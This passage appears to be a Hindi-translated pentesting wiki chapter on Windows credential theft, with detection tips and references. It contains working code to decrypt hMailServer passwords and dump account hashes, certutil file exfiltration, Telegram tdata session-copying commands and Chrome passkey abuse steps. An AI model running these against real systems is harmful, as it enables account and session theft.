इंस्टॉलेशन लेआउट के अनुसार, सटीक कॉन्फ़िगरेशन फ़ाइलें `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini`, और `C:\ProgramData\hMailServer\hMailServer.ini` जाँचें। पढ़े जा सकने वाला, गैर-रिक्त `[Security] AdministratorPassword=` मान hMailServer व्यवस्थापक पासवर्ड का हैश है; यह Windows Administrator पासवर्ड का प्रमाण नहीं है। यदि वह क्रेडेंशियल वापस मिल जाता है, तो किसी भी Windows खाते पर जाने के लिए पासवर्ड के पुनः उपयोग और लॉगऑन अधिकारों की स्वतंत्र रूप से पुष्टि करना आवश्यक है।

SQL CE डेटाबेस का उपयोग करने वाले इंस्टॉलेशन में, INI फ़ाइल का अलग `[Database] Password=` मान डेटाबेस की सुरक्षा करता है। पुराने इंस्टॉलेशन में यह मान स्थिर कुंजी `THIS_KEY_IS_NOT_SECRET` और 4-बाइट शब्दों के एंडियननेस स्वैप के साथ Blowfish द्वारा एन्क्रिप्ट किया जाता है। INI से हेक्स स्ट्रिंग लें और यह Python स्निपेट इस्तेमाल करें:<sup>[[2]](#references)</sup>

पहले पुष्टि करें कि मौजूदा खाते को INI और संबंधित SQL CE `.sdf` डेटाबेस **दोनों** पढ़ने की अनुमति है। INI का पासवर्ड डेटाबेस की सुरक्षा करता है; यह उसके भीतर संग्रहित मेलबॉक्स खाते के हैश से अलग है। उपयोग में चल रहे डेटाबेस की जाँच या अपग्रेड उसकी **कॉपी** पर करें, लाइव फ़ाइल पर कभी नहीं।

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

सादा-पाठ पासवर्ड मिलने पर, फ़ाइल लॉक से बचने के लिए SQL CE डेटाबेस की कॉपी बनाएँ, 32-बिट प्रोवाइडर लोड करें और हैश क्वेरी करने से पहले ज़रूरत पड़ने पर अपग्रेड करें:

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

`accountpassword` कॉलम hMailServer हैश फ़ॉर्मैट (hashcat मोड `1421`) का उपयोग करता है। क्रैक किया गया मेलबॉक्स पासवर्ड Windows उपयोगकर्ता खाते पर जाने का ज़रिया तभी बनता है, जब वही पासवर्ड किसी स्थानीय/डोमेन खाते में भी इस्तेमाल हो और उस खाते के पास आवश्यक रिमोट-लॉगऑन अधिकार हों।

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>LSA लॉगऑन कॉलबैक इंटरसेप्शन (LsaApLogonUserEx2)

कुछ टूलिंग LSA लॉगऑन कॉलबैक `LsaApLogonUserEx2` को इंटरसेप्ट करके **सादा-पाठ लॉगऑन पासवर्ड** कैप्चर करती है। इसका तरीका यह है कि ऑथेंटिकेशन पैकेज कॉलबैक को हुक या रैप किया जाए, ताकि क्रेडेंशियल **लॉगऑन के दौरान** (हैश किए जाने से पहले) कैप्चर हों और फिर डिस्क पर लिखे जाएँ या ऑपरेटर को लौटाए जाएँ। इसे आम तौर पर ऐसे हेल्पर के ज़रिए लागू किया जाता है जो LSA में इंजेक्ट होता है या उसके साथ रजिस्टर होता है, और फिर हर सफल इंटरैक्टिव/नेटवर्क लॉगऑन इवेंट के साथ उपयोगकर्ता नाम, डोमेन और पासवर्ड दर्ज करता है।<sup>[[1]](#references)</sup>

संचालन संबंधी टिप्पणियाँ:
- ऑथेंटिकेशन पथ में हेल्पर लोड करने के लिए स्थानीय एडमिन/SYSTEM अधिकार आवश्यक हैं।
- कैप्चर किए गए क्रेडेंशियल तभी दिखाई देते हैं जब लॉगऑन होता है (हुक के आधार पर इंटरैक्टिव, RDP, सर्विस या नेटवर्क लॉगऑन)।

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>SSMS में सहेजे गए कनेक्शन क्रेडेंशियल (sqlstudio.bin)

SQL Server Management Studio (SSMS) सहेजी गई कनेक्शन जानकारी को प्रति-उपयोगकर्ता `sqlstudio.bin` फ़ाइल में रखता है। विशेष डम्पर इस फ़ाइल को पार्स करके सहेजे गए SQL क्रेडेंशियल वापस पा सकते हैं। ऐसे शेल में जो केवल कमांड आउटपुट लौटाते हैं, फ़ाइल को अक्सर Base64 में एन्कोड करके और stdout पर प्रिंट करके बाहर निकाला जाता है।<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

ऑपरेटर की ओर, फ़ाइल को दोबारा तैयार करें और क्रेडेंशियल वापस पाने के लिए डम्पर स्थानीय रूप से चलाएँ:

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Chrome DevTools Protocol के ज़रिए ब्राउज़र सत्र और कुकी की चोरी

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Telegram Desktop `tdata` सत्र की चोरी

Telegram Desktop अपने **`tdata`** डायरेक्टरी में प्राधिकरण और खाते की स्थिति रखता है। कॉपी किए गए सत्र को संगत टूलिंग में लोड करके खाते के पासवर्ड के बिना प्रमाणीकरण किया जा सकता है, जब तक वह प्राधिकरण वैध रहता है; यदि स्थानीय डेटा एन्क्रिप्शन सक्षम है, तो चुराने वाले को उसका पासकोड भी चाहिए। प्रमाणित सत्र से पहचान संबंधी डेटा, संवाद और सदस्यता का मेटाडेटा, संदेश तथा डाउनलोड करने योग्य मीडिया उजागर हो सकते हैं।<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>खोज और अधिग्रहण

इंस्टॉल किए गए और पोर्टेबल, दोनों तरह के लेआउट खोजें; Microsoft Store के पैकेज नाम अलग-अलग हो सकते हैं, इसलिए उन पैकेज डायरेक्टरीज़ की सूची बनाएँ जिनमें `TelegramMessenge` हो और उनकी `LocalCache\Roaming` सबट्री की जाँच करें।<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

यदि सामान्य रीड विफल हों और प्रोसेस टोकन में **पहले से मौजूद तथा सक्षम** `SeBackupPrivilege` हो, तो बैकअप-अवेयर एक्सेस एक वैकल्पिक रास्ता देता है; इससे विशेषाधिकार प्राप्त नहीं होता और न ही प्रोसेस को उच्चतर अधिकार मिलते हैं। आवश्यक टोकन विशेषाधिकार मौजूद होने पर `CreateFileW` को `FILE_FLAG_BACKUP_SEMANTICS` के साथ इस्तेमाल करके बैकअप/रीस्टोर सेमैंटिक्स का अनुरोध किया जा सकता है और फ़ाइल-सुरक्षा जाँचों को अनदेखा किया जा सकता है, लेकिन केवल यह फ़्लैग किसी असंगत शेयरिंग लॉक को नहीं तोड़ता।<sup>[[10]](#references)[[11]](#references)</sup>

लाइव लॉक की गई फ़ाइलों के लिए **वॉल्यूम शैडो कॉपी** बनाएँ/पढ़ें; ACL से अवरुद्ध फ़ाइलों के लिए, `robocopy /B` बैकअप मोड का उपयोग करता है और फ़ाइल तथा डायरेक्टरी ACL को अनदेखा करता है।<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

बैंडविड्थ का ध्यान रखने वाला इम्प्लांट पहले केवल फ़ाइल-पथों की सूची भेज सकता है, फिर स्नैपशॉट आइडेंटिफ़ायर और C2 पर पहले से संग्रहित पथ प्राप्त कर सकता है, और केवल गुम फ़ाइलें अपलोड कर सकता है। इसलिए, `tdata` की पुनरावर्ती गणना के बाद होने वाले छोटे-छोटे वृद्धिशील ट्रांसफ़र भी सत्र की सफल चोरी दर्शा सकते हैं।<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>पहचान और रोकथाम

किसी गैर-Telegram प्रोसेस द्वारा `tdata` तक पुनरावर्ती पहुँच को `SeBackupPrivilege` सक्षम होने, बैकअप-सेमैंटिक्स वाले फ़ाइल ओपन, VSS गतिविधि, या `/B` का उपयोग करने वाले चाइल्ड `robocopy.exe` के साथ जोड़कर देखें। साथ ही, `%APPDATA%` और `%LOCALAPPDATA%\Packages`—दोनों की तेज़ी से गणना किए जाने और उसके बाद उसी प्रोसेस से आउटबाउंड कनेक्शन बनने की तलाश करें। सिस्टम के साथ छेड़छाड़ के बाद, अपरिचित सत्र समाप्त करने के लिए **सेटिंग्स → डिवाइस** (या **गोपनीयता और सुरक्षा → सक्रिय सत्र**) का उपयोग करें; केवल दो-चरणीय सत्यापन सक्षम करने से पहले ही चुराई गई अनुमति रद्द नहीं होती।<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Windows पर Chrome से पासकी / WebAuthn क्रेडेंशियल की चोरी

यदि **पीड़ित उपयोगकर्ता** के रूप में Windows होस्ट पर कोड निष्पादन प्राप्त हो जाए और वहाँ **Chrome + Google Password Manager से सिंक की गई पासकी** का उपयोग हो रहा हो, तो पासकी पोस्ट-एक्सप्लॉइटेशन का एक दिलचस्प लक्ष्य बन जाती हैं—भले ही **एडमिन/SYSTEM अधिकार न हों**।<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>दिलचस्प स्थानीय आर्टिफ़ैक्ट

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** में protobuf-एन्कोडेड **`WebauthnCredentialSpecifics`** रिकॉर्ड संग्रहित होते हैं। उसी उपयोगकर्ता के अधिकारों वाली प्रोसेस, सिंक की गई पासकी के **RP ID**, **उपयोगकर्ता नाम**, **क्रेडेंशियल ID** और एन्क्रिप्ट की गई निजी-कुंजी सामग्री की गणना कर सकती है।<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** में स्थानीय डिवाइस-नामांकन की स्थिति संग्रहित होती है, जैसे **`wrapped_identity_private_key`** और सिंक किए गए क्रेडेंशियल पुनर्प्राप्त करने के लिए इस्तेमाल किया जाने वाला रैप किया हुआ सीक्रेट।<sup>[[4]](#references)</sup>

त्वरित प्राथमिक जाँच:

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>TPM से बंधे कुंजी ब्लॉब का अब भी स्थानीय साइनिंग ऑरेकल के रूप में दुरुपयोग किया जा सकता है

यदि ब्राउज़र TPM-समर्थित पहचान कुंजी को **`NCRYPT_OPAQUE_KEY_BLOB`** के रूप में निर्यात करता है और उस ब्लॉब को उपयोगकर्ता की पहुँच योग्य स्थिति में संग्रहित करता है, तो मैलवेयर को कच्ची निजी कुंजी निकालने की **ज़रूरत नहीं** होती। यह ब्लॉब को **उसी मशीन** पर फिर से आयात करके स्थानीय TPM से हमलावर के नियंत्रण वाले डेटा पर हस्ताक्षर करने के लिए कह सकता है:<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

इसका अर्थ है कि **हार्डवेयर से बाइंडिंग डिवाइस से बाहर निर्यात होने से रोकती है, लेकिन संक्रमित एंडपॉइंट पर उसी उपयोगकर्ता के रूप में इस्तेमाल होने से नहीं**।

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>दुरुपयोग के व्यावहारिक रास्ते

1. **पासकी / डिवाइस-आइडेंटिटी रिले**<sup>[[4]](#references)</sup>
   - Chrome के LevelDB से `WebauthnCredentialSpecifics` की सूची निकालें।
   - पासकी लॉगिन शुरू करें और एक नया WebAuthn चैलेंज प्राप्त करें।
   - चोरी किए गए `wrapped_identity_private_key` ब्लॉब का उपयोग पीड़ित के TPM पर क्लाउड-ऑथेंटिकेटर अनुरोध बाइंडिंग पर हस्ताक्षर करने के लिए करें।
   - लौटाए गए assertion को relying party तक रिले करें।
   - यह खास तौर पर तब उपयोगी है जब RP `userVerification=preferred` स्वीकार करता हो या **`UV=0`** वाले assertions को अस्वीकार न करता हो।
2. **लंबित UV-कुंजी हाइजैक**<sup>[[4]](#references)</sup>
   - `passkey_enclave_state` को हटाकर या वैध हस्ताक्षरित `device/forget` ऑपरेशन भेजकर फिर से ऑनबोर्डिंग के लिए बाध्य करें।
   - अगर ऑनबोर्डिंग के बाद डिवाइस **`uv_key_pending`** स्थिति में हो, तो हमलावर-नियंत्रित UV सार्वजनिक कुंजी पंजीकृत करें।
   - अगर प्रदाता नई UV कुंजी के लिए attestation / सुरक्षित हार्डवेयर स्रोत की पुष्टि नहीं करता, तो बाद में हमलावर की कुंजी से किए गए हस्ताक्षरों को **`UV=1`** माना जाएगा।
3. **मास्टर-सीक्रेट / SDS रिकवरी की चोरी**<sup>[[4]](#references)</sup>
   - रिकवरी या दोबारा जुड़ने के लिए बाध्य करें, ताकि Chrome सिंक किया गया पासकी मास्टर सीक्रेट प्राप्त करे।
   - `passkey_enclave_state` के फिर से बनने/बदलने पर नज़र रखें, फिर जब प्लेनटेक्स्ट **सुरक्षा डोमेन सीक्रेट (SDS)** मेमोरी में मौजूद हो, तब Chrome की मेमोरी डंप करें।
   - प्राप्त SDS का उपयोग हर `WebauthnCredentialSpecifics` रिकॉर्ड के एन्क्रिप्ट किए गए फ़ील्ड डिक्रिप्ट करने और पोर्टेबल WebAuthn निजी कुंजियाँ पुनः प्राप्त करने के लिए करें।

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>DFIR / पहचान संबंधी सुझाव

- `passkey_enclave_state` को **हटाए जाने/फिर से बनाए जाने** पर निगरानी रखें।<sup>[[4]](#references)</sup>
- गैर-ब्राउज़र प्रक्रियाओं द्वारा Chrome के **`Sync Data\LevelDB`** तक असामान्य पहुँच पर अलर्ट करें।
- **Chrome मेमोरी डंप** या संदिग्ध क्रॉस-प्रोसेस मेमोरी पहुँच पर अलर्ट करें।
- बार-बार आने वाले **Google Password Manager रिकवरी PIN** प्रॉम्प्ट या अनपेक्षित री-ऑनबोर्डिंग की जाँच करें।
- ध्यान रखें कि WebAuthn का **`signCount`** अक्सर सिंक की गई पासकी के लिए उपयोगी नहीं होता, क्योंकि यह स्थिर रह सकता है; इसलिए क्लोन का पारंपरिक पता लगाना कमज़ोर होता है।
## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Unit 42 – उच्च-मूल्य वाले क्षेत्रों को निशाना बनाकर वर्षों तक चली, बिना पता चली कार्रवाइयों की जाँच](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo: SMTP के ज़रिए Word VBA मैक्रो फ़िशिंग → hMailServer क्रेडेंशियल डिक्रिप्शन → SYSTEM तक पहुँचने के लिए Veeam CVE-2023-27532](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – Ink Dragon के भीतर: एक गुप्त आक्रामक ऑपरेशन के रिले नेटवर्क और आंतरिक कार्यप्रणाली का खुलासा](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – पासकी को पार करना: पासवर्ड-रहित प्रमाणीकरण में एक नया अटैक सरफेस](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [क्रोमियम – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / CNG कुंजी संग्रहण](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Windows हैक करना: Microsoft सिस्टम और नेटवर्क पर हमले](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Active Directory डेटा स्टोर वास्तव में कैसे काम करता है: NTDS.dit के भीतर (भाग 1)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com - Lsass से दूरस्थ रूप से पासवर्ड डंप करना](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho ने Still टूलकिट के साथ अपना साइबर-जासूसी शस्त्रागार बढ़ाया](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – CreateFileW फ़ंक्शन और `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – Robocopy `/B` बैकअप मोड](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [Telegram FAQ – सक्रिय सत्र समाप्त करना](https://telegram.org/faq)
- [14] [Microsoft Learn: Remote Credential Guard और Restricted Admin](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn: क्रेडेंशियल सुरक्षा और प्रबंधन](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz - समर्थित इनपुट और त्वरित शुरुआत](https://github.com/nikaiw/VMkatz)
- [18] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUIC और Covert: HTTP/3-संचालित नए RAT दक्षिण-पूर्व एशियाई सरकारों को निशाना बनाते हैं](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
